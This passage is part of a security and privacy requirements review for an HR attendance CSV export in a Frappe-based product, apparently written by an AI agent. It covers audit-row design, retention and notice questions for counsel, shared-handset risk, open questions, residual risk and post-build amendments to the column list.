   and a legal question arrives months later.
2. **CERT-In §3 asks for 180 days of ICT logs** (baseline §3; *that section was verified
   24 Aug 2026 and is stale by our own rule — re-verify before quoting it*). A rotating
   2.1 MB file cannot evidence 180 days of anything.
3. **Surbhi has already decided this exact question once**, on 19 Nov 2026, for joiner
   exports: *"no export through the product without a record"*, implemented as
   `log_an_export` → `_write_joiner_row`, with the comment **"Row FIRST: if it cannot be
   written this refuses and no file is produced."** A second bulk export of personal data,
   two tenants later, with a weaker control, would be a decision to be inconsistent. If she
   wants that, it should be said out loud.
4. **The honesty line on screen says "downloads are logged"** (design §4.2). With a
   rotating file that sentence is true for a few weeks and then quietly false. We do not get
   to make a promise to an employee's employer that expires on its own.

**The cheapest rung that meets it — and I climbed the ladder.**

| Rung | Option | Verdict |
|---|---|---|
| 1 · already there | Frappe's own `Access Log` DocType (`frappe/core/doctype/access_log`, `make_access_log`) | **Rejected.** It records Desk exports and downloads; it has no field for our filters or scope, and wiring a portal endpoint into it would be a second meaning for one table. **Label: read** — I confirmed the DocType and `make_access_log` exist in the container; I did **not** read what it stores |
| 2 · configuration | — | nothing to configure |
| 3 · reuse an existing DocType | **`Alvoraa Photo Access Log`**, with one new `source` option, `"Attendance export"`. Fields: `viewed_by`, `viewed_at`, `viewed_on_date`, `source`, `reference_name` (Data). Written with `insert(ignore_permissions=True)`, `read/report/export` to System Manager and HR Manager only, no `create`/`write`/`delete` for anyone | **Recommended.** It already carries three non-photo kinds of event — `Joiner export (masked)`, `Joiner export (not masked)`, `Joiner purge` — so a bulk-export event is not a new meaning for the table, it is the fourth of the same. `reference_name` is a `Data` field and holds the compact filter and count string. Cost: one option in one JSON, one small writer function |
| 4 · new code | A new `Alvoraa Attendance Export Log` DocType | **Rejected for this slice.** It would be a cleaner model and that is not a reason. It also needs the two registrations a new DocType always needs — the `en.csv` row and the `subscription.py` class list — which is a release trap for one row a month |

**Two traps the implementer must be told about, both learned the hard way in this repo.**

- **An un-migrated `Select` option refuses the export.** `_write_joiner_row`'s docstring says
  so explicitly: *"A missing DocType or an un-migrated option list refuses too."* Because the
  row is written first and a failed write stops the file, **a release that ships the code
  before `bench migrate` adds the new `source` option turns the button into a refusal for
  every HR user.** The release plan must order the migrate before the code, and a test must
  assert the option exists in the installed meta (`frappe.get_meta(...).get_field("source").options`),
  not just in the JSON on disk.
- **A scoped HR person cannot read their own export rows.** `photo_log_query_conditions`
  routes through `_scope_sql`, which builds
  `` `tabAlvoraa Photo Access Log`.employee in (select name from `tabEmployee` where …) ``
  (**verified in code**). Our row has an **empty** `employee`, so it matches nothing for any
  caller who is narrowed, and is visible only to a caller for whom `_scope_sql` returns `""`
  — System Manager and Administrator. The joiner export rows have exactly the same property
  today. **That is the right answer** (audit is read by the tenant's System Manager, and an
  HR person should not be able to audit themselves), but it must be **stated**, not
  discovered: if Surbhi expects HR Manager to be able to read the export history, this needs
  a deliberate change and its own test.

**How it will be tested — and "the code calls a logger" is not a test.** The memory note
`alv391-security-log-never-written` is the whole reason this requirement is written the way
it is: seven call sites wrote refusals for months, every one of them was thrown away, and the
24 tests that covered them patched `log_refusal` and asserted **the call**. A call that goes
nowhere passed all of them.

So:

1. **Count the rows in the table**, before and after, for a successful export: exactly one
   new row, with `source == "Attendance export"`, `viewed_by == the caller`, and a
   `reference_name` containing the period, the filters and the count. Read the row back from
   the database; do not assert on a mock.
2. **One row per call, no more and no fewer** — a table test over the endpoint, mirroring
   `test_joiner_079`'s *"exactly one row and one line per call"*.
3. **Row-first, and a failed write refuses the export.** Make the insert fail (patch
   `frappe.get_doc` for that DocType to raise, or temporarily rename the `source` option) and
   assert: `frappe.throw` with the plain sentence, **no CSV in the response**, and no row. This
   is the assertion that proves the control is a control and not bookkeeping.
4. **Refusals are recorded too** — a scope refusal, a cap refusal and a rate-limit refusal
   each produce their row, with the right outcome word.
5. **If anyone keeps a `security_logger()` line as well** (I recommend against it, see the
   subtract pass), it must be proven by **reading the bytes back from the handler's own
   `baseFilename`**, exactly as `test_security_log_alv391.py` does. Nothing less counts.

---

### PRIV-2 · The record names no employee

**What must be true.** Neither the row nor any log line contains an employee name, an
employee id, a column value from the file, or the file's contents. A named-person filter is
recorded as *"one person was named"*, never as which person. The caller's own login id **is**
recorded — that is the point of the record.

**Why.** Two reasons. The baseline's own engineering rule (§5 conflicts table) is that *logs
carry document identifiers, never personal content*, because that is what makes log residency
and 180-day retention affordable. And the row is kept indefinitely (PRIV-5): a record that
named an employee would be a permanent copy of the very thing the retention engine is meant
to purge.

**How it will be tested.** Export with `employee=<id>` for a person the caller may see; read
the row back and assert the employee's id and name do **not** appear in any field of it.
Assert the same for `security.log` if a line is kept.

---

### PRIV-3 · What the screen promises matches what is recorded

**What must be true.** The honesty line's words "downloads are logged" (design §4.2) are true
of the mechanism actually shipped. If PRIV-1 ships as a durable row, the sentence may stand
as written. **If Surbhi chooses the log-line-only option instead, the sentence must change** —
to something that does not imply a lasting record. The UX designer asked for exactly this:
*"If the log is only `security_logger` (rotates at about 2 MB), the words 'are logged' must
not promise more than that."*

**How it will be tested.** A test that pins the English and Hindi strings of the honesty line
against the mechanism chosen. Yes, a string test — because this is the one place where a
sentence shown to a customer's HR team is a claim about a control, and claims about controls
are what this document exists to keep honest.

---

### PRIV-4 · No person's name in the file name

**What must be true.** The download file name carries the period, then Branch / Department /
chip if chosen, then the time the file was made. It **never** carries a person's name, even
when the file is one person's days. Characters outside A-Z, a-z and 0-9 are dropped from the
name (so a Hindi or Punjabi branch name is left out of the **name** and still appears in the
Branch **column**).

**Why.** A file name leaks further than a file: into browser history, download managers,
email subjects, shared-drive listings and screen shares. The design already decided this
(§6); it is restated as a requirement so it is tested.

**How it will be tested.** Export with a named person and assert their name and id are absent
from the returned file name. Export with a branch named in Devanagari and assert the file name
contains no non-ASCII bytes and the Branch column does contain the name. Assert the name
includes the period and a timestamp.

---

### PRIV-5 · How long the audit row is kept — **decision needed**

**What must be true.** A stated answer, by Surbhi, recorded in this slice.

**Where it stands.** `_write_joiner_row` records her decision of 19 Nov 2026: joiner export
rows are kept **indefinitely**, taken knowing counsel's 18 Sep 2026 position against
indefinite retention of personal data and that the rows name an HR user. There is **no purge
job and no setting for one, on purpose**, and the `source` field's own description says how a
future purge would be targeted — *"a WHERE clause, not a redesign"*.

**My recommendation.** Same answer, same reasoning: keep attendance-export rows indefinitely,
and build no purge job. The row names an HR *user*, not an employee, and carries no personal
content (PRIV-2), so the minimisation argument against it is weak and the defensibility
argument for it is strong — a grievance about "HR had my attendance" is answerable only from
this row. **But it is her decision, not mine to inherit**, because the two cases differ in one
way: a joiner export is about one person who has consented to a process, and this is about
everybody.

**⚠ COMPLIANCE.** Counsel has not been asked whether indefinite retention of a row naming an
HR employee's actions is acceptable under their 18 Sep 2026 position. **Who decides:** Surbhi
for the product answer; counsel for whether it is lawful. **Blocks:** the retention line in
the spec, and the questionnaire answer.

**How it will be tested.** A test asserting **no scheduled job deletes rows with
`source = "Attendance export"`** — the negative is the requirement. If the answer changes to a
period, the test becomes: seed an expired row, run the job, assert it is gone and a
non-expired one survives.

---

### PRIV-6 · What the employee is told, and what we tell the customer — **⚠ COMPLIANCE**

**The question.** Does an employee need a notice line telling them that HR can download their
attendance, and that a copy may exist outside the system?

**What I can establish.**

- **There is no employee-facing privacy-notice object in this product.** The only notice text
  setting I found is `alvoraa_joiner_notice_text` in `people_settings.py` (**proven**: grep for
  `notice` in that file returns only `NOTICE_KEY` and its uses), and it is for joiners.
  `compliance-feature-map.md` rows **A7** (consent and notice registry) and **G1** (privacy
  notice surfaced in-product, versioned, in the employee's language) both carry Status `?` —
  i.e. not built. So a notice line to employees is **a new surface**, not a line added to an
  existing one.
- **DPDP's notice duty (s.5) sits in ss.3-17, which commence about 13 May 2027** (baseline §2,
  phase dates re-checked 23 Nov 2026). It is not enforceable today.
- **The duty is the customer's, as employer**, not ours. **[ASSUMPTION]** we are the processor
  and they are the fiduciary — the baseline says this is unconfirmed and counsel must settle it.
  This assumption is load-bearing for the whole answer and **must not reach a customer
  document unmarked**.

**My recommendation, and I am not a lawyer.** Do **not** build an employee notice screen in
this slice. It would be the first piece of a notice registry nobody has designed, built for
one feature, and it is the shape that produces a control nobody can operate. Instead:

1. **Keep the HR-facing honesty line** that is already designed (§4.2) and the post-download
   sentence *"Share it only with people who need it."* Those are the words that change
   behaviour, and they land on the person who makes the copy.
2. **Write one paragraph for the customer**, in `docs/security/questionnaire-answers.md`, that
   the customer can lift into their own employee notice. It must say plainly: HR roles can
   download attendance facts for the people they are entitled to see; every download is
   recorded with who, when and what filters; the file contains no pay, no leave reason, no
   location and no photo; **and once downloaded the file is in the customer's hands and outside
   our controls, including any copy on a personal or shared device.**
3. **Put the notice question to counsel as one question**, below.

**⚠ COMPLIANCE — the question for counsel, and what it blocks.**

> We are adding a button that lets a customer's HR staff download a CSV of attendance facts
> (dates, status, first-in and last-out times, hours, punch counts, late and early flags) for
> the employees they are entitled to see — up to a few hundred people, up to 92 days, in one
> file. The file is not stored by us; each download writes a permanent row naming the HR user,
> the time, the filters and the row count, but no employee. We believe we are the processor and
> the employer is the fiduciary. **(a)** Does the employer need to tell employees that this
> download capability exists, and if so does it belong in a general privacy notice rather than
> in the product? **(b)** Is a permanent audit row naming an HR employee's download actions
> consistent with your 18 Sep 2026 position against indefinite retention of personal data?
> **(c)** Is there anything we must say to the customer, in writing, about the file being
> outside our controls once downloaded?

**Who decides:** counsel on (a), (b) and (c); Surbhi on what we build in response.
**Blocks:** the spec's notice and retention lines, and the questionnaire paragraph. **It does
not block the build** — the fail-closed default is: no employee notice screen in slice 100, the
HR-facing honesty line as designed, the durable row as PRIV-1, and the paragraph written for
the customer before the feature reaches a customer.

---

## 8. The phone, the shared handset, and what actually mitigates it

**Decided, 8 Dec 2026 (D-A): the button shows on phones too, full width.** Surbhi chose this
knowing attendance files can be saved onto shared frontline handsets. **I am not reopening it.**
What follows is the risk described, and what does and does not mitigate it.

**The risk, concretely.** An HR user signs in on a phone — possibly a handset shared between
shifts at a store — presses Download, and a CSV of up to a few hundred people's arrival and
departure times lands in that device's Downloads folder. It stays there after they sign out.
It survives a password change. It is readable by the next person to pick the phone up, by any
app with storage permission, and by any backup that device is syncing to. **We can never
delete it**, and we will never know it is there.

**What mitigates it, honestly ranked.**

| Mitigation | Strength |
|---|---|
| **The role gate** (SEC-5): only HR Manager / System Manager accounts can produce the file at all, so the population of phones that can hold one is small and named | **Real.** This is the main control |
| **The scope check** (SEC-1 to SEC-4): the file on a store HR person's phone holds their store, not the company | **Real.** It bounds the damage |
| **The durable row** (PRIV-1): we can answer "who downloaded what, when" after a handset goes missing — which is what a breach assessment needs within CERT-In's 6 hours | **Real, and it is the detection.** Without it we could not even begin |
| **15 columns and no more** (SEC-12): no pay, no reason, no location, no photo | **Real.** It is the data-minimisation control, and it is why this is a bad day rather than a notifiable disaster |
| The post-download sentence "Share it only with people who need it" | **Weak but worth having.** It is the only thing that reaches the person at the moment they make the copy |
| The UX designer's rejected Option B (no button on a phone) | **Would have been a courtesy, not a control** — their own words. Any phone browser can request the desktop site. **Do not describe it to a customer as a safeguard even in the counterfactual** |

**What I will not write anywhere:** that the phone behaviour is controlled. It is accepted.
It belongs in residual risk with her name and the date, and it is there.

**One thing that would genuinely reduce this, and is out of scope:** the Reimagined option in
the brief §3a — answering "held days by branch" on screen so the file is not needed. Noted so
the file is understood as a stopgap, not the destination. **Not for this slice.**

---

## 9. Open questions

### Must know — these block the spec or my verdict

**Q1 · Does `HR User` get the button? — Surbhi, with my recommendation**

*My reading.* The decided list is HR Manager and System Manager, her words taken literally
(`00-decisions.md` #3). But `HR User` holds `submit` on Attendance Request (**proven**, the
DocType JSON), so `_may_review()` is true for them and **they already see the whole team view
with full HR scope today**. `permitted_companies` treats HR User as a first-class HR scope
holder (`HR_ROLES = {"HR Manager", "HR User"}`, **proven**). The ALV-259 fixture builds its
"store HR person" as `roles=("HR User",)` — that is what the codebase thinks a store HR person
is.

*What is ambiguous.* Whether "HR manager" in her message of 8 Dec meant the Frappe role
`HR Manager` or the job. If it meant the job, HR User is in. If it meant the role, store HR
loses a capability the brief (§8) and the design (§1) both promise them.

*Why it changes the control.* It changes SEC-5's role list, the design's lock-out sentence
(D-E), and whether `01b-ux-design.md` §1's persona table is true as written. It does **not**
change SEC-1 to SEC-4: whoever gets the button, the scope check underneath is identical.

*The one question.* **Should an `HR User` — the role a store's HR person actually holds — get
the download button, with their existing branch scope?**

*My recommendation.* **Yes, add `HR User`.** Least privilege is about *data*, not about role
names, and the data an HR User gets is unchanged — they can already read every one of these
15 facts on screen, for exactly these people, and the server narrows them identically. Adding
the role widens *what they can do with data they already see*; excluding it does not protect
anybody, it just sends the store HR person to ask someone with HR Manager to download it for
them — which is a **wider** file in a **less** accountable pair of hands. That is the usability
trap in my own priority order (#7): a control people route around is not a control.

*Fail-closed default I will apply meanwhile.* The decided list as written — **HR Manager and
System Manager only**. Narrower is the safe side of an open question, and widening later is one
line plus one test. I will verify against whatever she decides.

**Q2 · DTC's own roles — what must be checked before release, and by whom**

*My reading.* DTC has custom roles: HR User, Payroll team, HR Data Officer (memory,
7 Dec 2026). The brief worries they will be locked out.

*What I can establish.* On **31 Oct 2026** Surbhi stated, recorded in
`test_team_scope_259.py`'s own docstring: *"none have such permission on dtc, grace or aahr"* —
referring to a tenant role holding `submit` on Attendance Request without an HR role.
**Inference, and I want it checked:** if that is still true, then Payroll team and HR Data
Officer **cannot open the team attendance view at all today**, so the role list takes nothing
away from them, and the only population affected is HR User accounts (Q1).

*What is ambiguous.* Whether it is still true on 8 Dec 2026, and how many DTC accounts hold
`HR User` without `HR Manager`.

*Why it changes the control.* If a DTC role has since been granted `submit` on Attendance
Request, that role sees **everybody on the tenant** on this page today — because neither arm
of `team_days`' narrowing condition applies to them. That is a pre-existing finding the test
docstring explicitly says must be revisited **before** such a permission is granted, and it
would make the export a wider surface than anyone has reviewed.

*The one question.* **Before release, on DTC: (a) how many accounts hold `HR User` but not
`HR Manager`, and (b) does any custom role now hold `submit` on Attendance Request?**

*Who can answer it.* **Not me — I may not probe production**, and there is no DTC data on any
bench I may touch. The business analyst or Surbhi, from the tenant's role assignments, before
release. **I could not check that.**

*Fail-closed default meanwhile.* The role list as decided, and the spec says in writing that
the DTC check is a release gate, not a nice-to-have.

**Q3 · The durable row — D7, mine to recommend, hers to accept**

Answered in full in PRIV-1. The question she must answer: **one durable row in
`Alvoraa Photo Access Log` with a new `source` option, written first, refusing the export if it
cannot be written — yes?** My recommendation: yes. If the answer is no, PRIV-3 forces the
honesty line to stop saying "downloads are logged", and I would record that as dangerous debt,
not as an accepted trade-off.

### Should know

**Q4 · Add `attendance_correction` to the discovered endpoint-guard test?** One line in
`test_endpoint_guards_045.py`, and every future endpoint in the module is covered. **Caveat:**
it also applies the three checks to the 10 existing whitelisted functions there, and I have not
run it, so it may go red on pre-existing gaps. Surbhi, with the test engineer. If no, the three
guard tests for the new endpoint are still mandatory (SEC-5).

**Q5 · Does the export inherit a feature switch?** `team_days` has no `enabled_features` check
(**verified in code** — the only capability switch in it, `manager_on_behalf_on()`, gates
`can_raise` and nothing else). So if a company has the attendance module off, the endpoint
still answers when called by hand, even though the tab should not be there (ALV-577's shape).
Low value, one record's worth of blast radius, and I am **not** raising a requirement for it —
it goes in the worries list.

### Nice to know

**Q6 · The two doors.** DTC's Payroll team can already export Attendance from Desk (memory,
7 Dec 2026), which leaves only Frappe's own `Access Log` row (`frappe/core/doctype/access_log`
exists with `make_access_log` — **verified by running it** in the container; I did **not** read
what it stores). So one door will be logged richly and the other thinly. Her 7 Dec decision was
to leave Desk as is. Nothing in this slice changes it; it is worth one sentence in the
questionnaire answer so a reviewer is not surprised.

---

## 10. Worries — things I cannot yet write as *this actor, calling this path, sees this data*

These are **not findings**. They are stated separately on purpose.

1. **The 15-second client timeout creating retries** (Bad news 4). I have proven the constant
   and the regex. I have **not** measured a single export, so I cannot say which cap value puts
   us over it. It is DevOps' OPS-8 to measure and the analyst's to spec.
2. **No feature-switch check on the endpoint** (Q5).
3. **Whether `bench backup` includes files on our deploy** — DevOps marked it not checked and so
   do I. It matters only if somebody ignores SEC-7, which is why SEC-7 is written as a test and
   not as advice.
4. **Whether the `source` Select option reaches a tenant's installed meta on migrate** — I have
   read the trap in `_write_joiner_row`'s docstring and the release ordering it implies. I have
   **not** run a migrate to confirm the option lands. The test in PRIV-1 is written to catch it.
5. **Hindi strings are machine-drafted** (design, Q3 there). A refusal sentence that reads
   wrongly in Hindi is a privacy control nobody can follow. A native reader before release.
6. **I have not seen this screen in a browser, as any role.** Everything above is read from
   `origin/dev` source and from two read-only container commands. AR1 is still code-read only.

---

## 11. What I could not check, and the access I would need

| What | Why not | What would settle it |
|---|---|---|
| DTC's role assignments and real row counts | Production wall. No DTC data on any bench I may touch | Surbhi or the analyst reading the tenant's roles, before release |
| That `security.log` is non-empty on **production** | I may not probe production | Someone with server access reading `ls -la logs/security.log`; or simply accept PRIV-1, which makes the question moot |
| Whether the new `source` option survives a migrate | I ran no migrate | The test in PRIV-1, run on a bench |
| Whether `_csv_cell`'s guard is sufficient in the Excel versions DTC uses | No Excel | The test engineer opening the sample file the prototype can already write |
| Whether the role list locks out a real person at DTC | Same as row 1 | Same as row 1 |
| AR1 in a browser | I ran nothing in a browser | One browser run — already Q2 in the design |
| The current text of the CERT-In directions and DPDP phase dates | Baseline §3 is **106 days old**. I did not re-verify a primary source in this run | A primary-source re-read before anything here is quoted to a customer. **I am flagging it as my own stale item, in the file I own** |

---

## 12. Residual risk

| # | What remains | Who accepts it | Date |
|---|---|---|---|
| R1 | **A downloaded file is outside our controls for ever**, including a copy on a shared frontline handset. The role gate, the scope check, the 15-column limit and the durable row bound it; nothing prevents it | **Surbhi**, decisions D-A and the brief's §13 "Accept" rows | 8 Dec 2026 |
| R2 | **An HR Manager with no company and no branch entitlement sees every active employee**, and so can download them. Pre-existing, deliberate, pinned by `test_central_hr_with_no_company_entitlement_still_sees_everybody` | Pre-existing acceptance (ALV-259, Oct 2026). **Carried into this slice unchanged** — Surbhi to re-affirm now that it means a *file*, not a screen | 8 Dec 2026, pending |
| R3 | **A tenant role holding `submit` on Attendance Request with no HR role would see everybody.** Accepted 31 Oct 2026 on the ground that no tenant has such a role. The role gate in SEC-5 means it cannot reach the *export* — but it can still reach the *screen* | Surbhi, 31 Oct 2026, re-checked by Q2 before release | 8 Dec 2026 |
| R4 | **Branch is the person's branch today, not on the day**; a leaver is missing (Active only); the file is a snapshot. All said on screen, none fixed | Surbhi, brief §6 "do NOT guarantee" | 8 Dec 2026 |
| R5 | **The Desk export of Attendance remains, logged only by Frappe's own `Access Log`.** Two doors, two standards of record | Surbhi, 7 Dec 2026 | 8 Dec 2026 |
| R6 | **The baseline's CERT-In and DPDP sections are 106 days old.** I am relying on them in this document and flagging it rather than quietly trusting them. **I own this file and this is my debt** — *temporary debt; removed by a primary-source re-read* | Me, to clear | 8 Dec 2026 |

**Label on what I am leaving behind:**

- R1, R4, R5 — **intentional trade-offs**, named and dated.
- R2 — **acceptable simplification**, but it needs her word again now that the consequence is a
  file rather than a screen.
- R3 — **temporary debt**; removed by the Q2 check on DTC before release.
- R6 — **temporary debt**; removed by a primary-source re-read of the baseline.
- **If PRIV-1 ships as a rotating log line instead of a durable row, that is dangerous debt and
  I will escalate it rather than list it in a table.**

---

## 13. Subtract pass — what I removed

I read this document again asking only *what can I delete and still meet the requirement?*

**Removed:**

- **A second record.** The joiner precedent writes both a `security_logger()` line and a durable
  row. I require **the row only**. The line adds a weeks-long duplicate of a permanent record,
  and two records of one event drift. One mechanism, not ten reminders.
- **A new `Alvoraa Attendance Export Log` DocType.** Cleaner model, no new capability, and it
  carries a release trap (two registrations). Rung 3 reuse instead.
- **A new audit-reading screen.** System Manager already has Desk list and report on the existing
  DocType.
- **A requirement about leading-space formula injection.** Excel does not run `" =1+1"`
  (inferred). If it ever matters it is one character in the existing shared helper.
- **A requirement for an employee notice screen.** It would be the first brick of a notice
  registry nobody has designed, built for one feature. Replaced by one paragraph for the
  customer and one question for counsel.
- **A separate `SEC` requirement for the leaver fence and one for the inactive-record fence.**
  Both are cases inside SEC-2's test battery, not requirements of their own. A long list buries
  the items that matter.
- **A separate `SEC` requirement for the 15-second client timeout.** It is real and proven, but
  it is a reliability and DevOps item; it is reported in Bad news 4 and in the worries list, not
  padded into the SEC list.
- **A requirement for a feature-switch check on the endpoint** (Q5). One record of blast radius,
  no stated obligation. Worries list.
- **Any new CI gate, log pipeline or security tool.** None is needed: the existing
  `security_logger`, `_limited`, `_csv_cell`, `permitted_*` helpers and the existing test
  patterns cover everything above.

**Kept, and why:** every one of SEC-1 to SEC-12 and PRIV-1 to PRIV-6 guards a failure I can name
in §5's abuse table, with an actor, a path and the data they would see. Nothing in the list is
there to look thorough.

---

## Handoff to the business analyst

Every `SEC` and `PRIV` item above must trace to at least one acceptance criterion. The ones most
easily lost in translation:

1. **SEC-1's structural test** — the acceptance criterion is *"the export endpoint contains no
   query against Employee, Attendance or Employee Checkin"*, not *"the export is scoped"*.
2. **SEC-2's observability clause** — the fixture **must** insert submitted Attendance rows for
   all three people, and each test must assert its own file is non-empty before asserting what is
   absent.
3. **SEC-12's allow-list** — header set equality, and the writer names its columns explicitly.
4. **PRIV-1's row-first ordering** — *"if the row cannot be written, no file is produced"* is the
   criterion. "A row is written" is not.
5. **PRIV-3** — the honesty line's words are an acceptance criterion, tied to whichever audit
   mechanism Surbhi approves.
6. **Q1 and Q2 are release gates**, not open questions to carry forward silently.

**I specified nothing I will later build, and I wrote no code.** At review I will mark each item
met / partial / not met against the diff and the tests, and a Blocker from me blocks the slice —
the user decides what happens next, not me.

---

## Amendments after the build — 9 December 2026 (Q-16, by me, the owner of this file)

Five things in this document were overtaken by Surbhi's decisions of 8 December 2026.
The original text above is left as written; these amendments win where they differ.
Each names the decision it comes from.

1. **SEC-12 says 15 columns. It is 16.** Q-6, 8 Dec: the file carries **both**
   identifiers — `Record ID` (the Employee record name, e.g. `PPJ-0010`) and
   `Employee number` (the payroll number). The agreed header, in order, is: Record ID,
   Employee number, Name, Company, Branch, Department, Date, Status, Shift, First in,
   Last out, Hours, Punches, Late in, Left early, Needs a look. Everything else in
   SEC-12 stands, including "no designation" and the allow-list test.
2. **SEC-11's guard is Frappe's own, not `_csv_cell`.** D-5, 8 Dec:
   `frappe.utils.csvutils.escape_formula_injection`, so the module does not import
   `performance_api` and drag in `alvoraa_goals`. Its triggers are `=`, `+`, `-`, `@`,
   tab and carriage return (**proven**, read `csvutils.py` in container `attx-bench`,
   9 Dec 2026). Same requirement, different helper.
3. **SEC-5's role list is wider, and there is a third gate.** Q-1 (8 Dec, reversed) adds
   **HR User**; Q-5 (8 Dec) adds a third test that SEC-5 did not have: the caller's
   `permitted_companies()` must not be empty. So the gate is: an HR role or System
   Manager, **and** the right that opens the team screen, **and** a company limit. The
   fail-closed default I recorded in Q1 above ("HR Manager and System Manager only") is
   **superseded** by her decision.
4. **PRIV-1 no longer asks for a row on a `refused: too many` call.** D-3, 8 Dec: the
   rate limiter refuses before the function body runs, and a row for each of those would
   recreate the flood it exists to stop. The other three outcomes keep their rows.
5. **Residual risk R2 is closed for the download.** Q-5 means the HR login with no
   company entitlement — the one that sees every active employee on the screen — gets no
   file at all. R2 remains true of the **screen**, which this slice did not change.

**Still open from this document, unchanged:** PRIV-5's retention decision (Q-4) and
PRIV-6's three counsel questions. R6, the stale baseline, is partly reduced: the DPDP
commencement date was re-checked against published commentary on 9 Dec 2026 and is still
about **13 May 2027**; the Gazette text itself was not read, and the CERT-In section is
still 24 Aug 2026.

---

## Amendment after the build — 12 December 2026 (ALV-649)

One further change, after the 9 December block above. The original text stands except
where this says otherwise.

1. **SEC-12 now says 17 columns, not 16.** Surbhi's decision, 12 Dec 2026 (ALV-649): the
   file gains a **`Counted`** column immediately after `Punches`. The agreed header, in
   order, is: Record ID, Employee number, Name, Company, Branch, Department, Date, Status,
   Shift, First in, Last out, Hours, **Punches, Counted**, Late in, Left early, Needs a
   look. Everything else in SEC-12 stands, including "no designation" and the allow-list
   test. **The counts, in order: 15 at first, 16 from 8 Dec (Q-6), 17 from 12 Dec.**

2. **Why the column exists, for the next reader of this file.** A card reader often reads
   the same card twice as somebody walks past, so the number of scans **saved** is not the
   number the system **counts** (`payroll_rules.DUPLICATE_PUNCH_MINUTES = 2`). `Punches`
   was the saved number; the hold decision used the counted one. A correct held day
   therefore looked like a system fault. Both numbers are now printed.

3. **Privacy: nothing new is exposed.** `Counted` is a whole number derived from scans the
   caller is already entitled to see, by the same scope rules as `Punches`. It is not a
   time, a place or a new piece of personal data, and it is covered by the existing
   PRIV-4 analysis unchanged. **N-12's range becomes columns 10-17.**

4. **One risk, and it is not a security one.** Inserting the column mid-file moves
   `Late in`, `Left early` and `Needs a look` each one position to the right. Nothing
   inside this system reads the file by column position; anything the customer has built
   outside it might. **DTC must be told.** Appending at the far right was considered and
   rejected: the two numbers have to be read together.

**Still open, unchanged by this amendment:** PRIV-5's retention decision (Q-4), PRIV-6's
three counsel questions, and R6's stale baseline.
